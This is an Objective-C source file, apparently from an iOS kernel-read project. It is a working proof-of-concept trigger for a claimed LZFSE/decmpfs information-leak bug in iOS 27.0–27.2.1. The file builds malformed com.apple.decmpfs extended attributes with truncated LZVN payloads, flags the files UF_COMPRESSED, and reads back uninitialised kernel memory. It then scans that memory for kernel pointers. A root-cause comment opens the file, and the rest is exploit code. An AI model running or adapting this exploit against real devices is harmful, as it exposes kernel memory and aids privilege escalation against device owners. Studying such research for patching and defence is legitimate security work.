//
//  decmpfs_kread.m
//  ios-krw2 — trigger for CVE-2026-132470 / CVE-2026-112411 (Compression).
//
//  Root cause (recovered from the 27.2.1 -> 27.3 diff of
//  AppleFSCompressionTypeZlib text+0x5404, the LZFSE decoder):
//
//    LZFSE `bvxn` (LZVN-compressed) block handling returned DST_FULL (-2)
//    whenever lzvn_decode() stopped early with input remaining and output not
//    full (truncated payload or invalid opcode). The decmpfs fetch wrapper
//    (text+0x78cc -> text+0x3cd4) interprets -2 as "destination buffer full"
//    and reports the full destination capacity as bytes_read. The caller then
//    copies that many bytes of the uninitialised destination buffer to the
//    user (XNU only zeroes bytes after bytes_read).
//
//  Trigger: a file with com.apple.decmpfs xattr:
//    - 16-byte decmpfs disk header, compression_type = 11 (LZFSE xattr),
//      uncompressed_size = raw_size
//    - payload = LZFSE stream: `bvxn` block header (magic, raw_size,
//      payload_len) followed by an LZVN payload that stops early without
//      filling the output buffer.
//    - chflags(path, UF_COMPRESSED) so the VFS routes reads through decmpfs.
//
//  On iOS 27.0 – 27.2.1 the read returns raw_size bytes of uninitialised
//  kernel page-cache/UPL memory. 27.3 added the destination-pointer check in
//  the 0x68f8 block and returns an error / actual byte count instead.
//

#import <Foundation/Foundation.h>
#import <sys/xattr.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <stdarg.h>

#import "decmpfs_kread.h"

#ifndef UF_COMPRESSED
#define UF_COMPRESSED 0x00000020
#endif

extern void log_write(const char *msg);

static void ck_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void ck_log(const char *fmt, ...) {
    char b[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    log_write(b);
}

typedef struct __attribute__((packed)) {
    uint32_t magic;              // 0x636d7066 ('fmpc' little-endian? decmpfs magic)
    uint32_t type;               // 11 = LZFSE inline xattr (7 = LZVN inline)
    uint64_t uncompressed_size;
} decmpfs_hdr_t;

static void put_le32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16); p[3] = (uint8_t)(v >> 24);
}

// Build an LZFSE stream containing one `bvxn` (LZVN) block.
// payload/payload_len are copied verbatim after the 12-byte bvxn header.
static size_t build_bvxn(uint8_t *out, size_t outcap, uint32_t raw_size,
                         const uint8_t *payload, uint32_t payload_len) {
    if (outcap < 12 + payload_len) return 0;
    put_le32(out + 0, 0x6e787662);   // "bvxn" little-endian bytes: 62 76 78 6e
    put_le32(out + 4, raw_size);
    put_le32(out + 8, payload_len);
    memcpy(out + 12, payload, payload_len);
    return 12 + payload_len;
}

// Build a valid LZFSE `bvx-` uncompressed block + `bvx$` end marker.
static size_t build_valid_lzfse(uint8_t *out, size_t outcap,
                                const uint8_t *raw, uint32_t raw_len) {
    if (outcap < 8 + raw_len + 4) return 0;
    put_le32(out + 0, 0x2d787662);   // "bvx-"
    put_le32(out + 4, raw_len);
    memcpy(out + 8, raw, raw_len);
    put_le32(out + 8 + raw_len, 0x24787662); // "bvx$"
    return 8 + raw_len + 4;
}

static int run_payload_case(const char *dir, const char *name, uint32_t raw_size,
                            const uint8_t *payload, uint32_t payload_len,
                            int control_mode) {
    char path[1200];
    snprintf(path, sizeof(path), "%s/decmpfs_%s.bin", dir, name);

    uint8_t x[1024];
    decmpfs_hdr_t h;
    h.magic = 0x636d7066;
    h.type = 11;                     // DECMPFS_TYPE_LZFSE_ATTR
    h.uncompressed_size = raw_size;
    size_t xlen = sizeof(h) + payload_len;
    if (xlen > sizeof(x)) {
        ck_log("[ck] %s: xattr too big (%zu)", name, xlen);
        return 0;
    }
    memcpy(x, &h, sizeof(h));
    memcpy(x + sizeof(h), payload, payload_len);

    unlink(path);
    int fd = open(path, O_CREAT | O_RDWR, 0644);
    if (fd < 0) {
        ck_log("[ck] %s: open(create) failed errno=%d %s", name, errno, strerror(errno));
        return 0;
    }
    close(fd);

    int rc = setxattr(path, "com.apple.decmpfs", x, xlen, 0, 0);
    int e = errno;
    if (rc != 0) {
        ck_log("[ck] %s: setxattr com.apple.decmpfs failed errno=%d %s", name, e, strerror(e));
        unlink(path);
        return 0;
    }

    // decmpfs_file_is_compressed() requires UF_COMPRESSED; chflags also
    // truncates the data fork to zero (the payload lives in the xattr).
    rc = chflags(path, UF_COMPRESSED);
    e = errno;
    if (rc != 0) {
        ck_log("[ck] %s: chflags(UF_COMPRESSED) failed errno=%d %s", name, e, strerror(e));
        unlink(path);
        return 0;
    }

    ck_log("[ck] %s: xattr set (type=11 raw=%u payload=%u) + UF_COMPRESSED",
           name, raw_size, payload_len);

    fd = open(path, O_RDONLY);
    if (fd < 0) {
        ck_log("[ck] %s: open(read) failed errno=%d %s", name, errno, strerror(errno));
        unlink(path);
        return 0;
    }
    uint8_t *buf = calloc(1, raw_size ? raw_size : 1);
    ssize_t total = 0;
    if (buf) {
        while ((size_t)total < raw_size) {
            ssize_t n = read(fd, buf + total, raw_size - (size_t)total);
            if (n <= 0) break;
            total += n;
        }
    }
    int rerr = errno;
    close(fd);
    if (!buf) { unlink(path); return 0; }

    if (control_mode) {
        int ok = (total >= 16 && memcmp(buf, "HELLO-DECMPFS!!!", 16) == 0);
        ck_log("[ck] %s: CONTROL read=%zd ok=%d first16='%.*s'", name, total, ok,
               16, (int)(total < 16 ? total : 16), buf);
        free(buf);
        unlink(path);
        return ok ? 1 : 0;
    }

    int ptrs = 0, nonzero = 0;
    for (ssize_t i = 0; i + 8 <= total; i += 8) {
        uint64_t v;
        memcpy(&v, buf + i, 8);
        if (v != 0) nonzero++;
        if ((v >> 40) == 0xffffffULL || (v >> 32) == 0xfffffff0ULL) {
            ptrs++;
            if (ptrs <= 8)
                ck_log("[ck] %s: kernel-ptr-like @ +0x%zx = 0x%016llx",
                       name, (size_t)i, (unsigned long long)v);
        }
    }
    char hex[3 * 48 + 1];
    size_t show = (size_t)total < 48 ? (size_t)total : 48;
    for (size_t i = 0; i < show; i++) snprintf(hex + i * 3, 4, "%02x ", buf[i]);
    ck_log("[ck] %s: read=%zd errno=%d nonzero_qwords=%d ptr-like=%d first48=%s",
           name, total, rerr, nonzero, ptrs, hex);
    free(buf);
    unlink(path);
    return ptrs > 0 ? ptrs : (nonzero > 0 ? 1 : 0);
}

int decmpfs_kread_probe(void) {
    @autoreleasepool {
        NSString *tmp = NSTemporaryDirectory();
        if (!tmp.length) {
            ck_log("[ck] no tmp dir");
            return 0;
        }
        const char *dir = tmp.fileSystemRepresentation;
        ck_log("[ck] ---- decmpfs LZFSE leak probe — CVE-2026-132470 / 112411 ----");

        // 0. Control: valid type-11 LZFSE inline file must read back correctly.
        uint8_t ctrl[64];
        const char *hello = "HELLO-DECMPFS!!!";
        size_t ctrl_len = build_valid_lzfse(ctrl, sizeof(ctrl), (const uint8_t *)hello, 16);
        int ctrl_ok = run_payload_case(dir, "ctrl_valid_lzfse", 16, ctrl,
                                       (uint32_t)ctrl_len, 1);

        int hits = 0;
        // 1. bvxn block with payload_len=1, payload=0x06 (EOS token needing 8
        //    bytes -> lzvn_decode returns immediately with zero progress).
        uint8_t p_eos[1] = { 0x06 };
        uint8_t s1[128];
        size_t l1 = build_bvxn(s1, sizeof(s1), 0x1000, p_eos, 1);
        hits += run_payload_case(dir, "bvxn_eos_trunc_4k", 0x1000, s1, (uint32_t)l1, 0);

        // 2. Same with opcode 0xE1 (sml_l, L=1, needs 2+ bytes -> truncated).
        uint8_t p_sml[1] = { 0xE1 };
        uint8_t s2[128];
        size_t l2 = build_bvxn(s2, sizeof(s2), 0x1000, p_sml, 1);
        hits += run_payload_case(dir, "bvxn_sml_trunc_4k", 0x1000, s2, (uint32_t)l2, 0);

        // 3. Undefined opcode 0x1E (udef -> immediate return, no progress).
        uint8_t p_udef[1] = { 0x1E };
        uint8_t s3[128];
        size_t l3 = build_bvxn(s3, sizeof(s3), 0x1000, p_udef, 1);
        hits += run_payload_case(dir, "bvxn_udef_4k", 0x1000, s3, (uint32_t)l3, 0);

        // 4. Partial progress: sml_l L=1 literal 'A', then truncated EOS.
        //    Writes 1 byte then returns early; old code still returns DST_FULL.
        uint8_t p_prog[3] = { 0xE1, 'A', 0x06 };
        uint8_t s4[128];
        size_t l4 = build_bvxn(s4, sizeof(s4), 0x1000, p_prog, 3);
        hits += run_payload_case(dir, "bvxn_progress_4k", 0x1000, s4, (uint32_t)l4, 0);

        // 5. Larger leak window (16 KiB) with the zero-progress EOS payload.
        uint8_t s5[128];
        size_t l5 = build_bvxn(s5, sizeof(s5), 0x4000, p_eos, 1);
        hits += run_payload_case(dir, "bvxn_eos_trunc_16k", 0x4000, s5, (uint32_t)l5, 0);

        ck_log("[ck] decmpfs probe done — control_ok=%d leak_hits=%d", ctrl_ok, hits);
        return hits;
    }
}
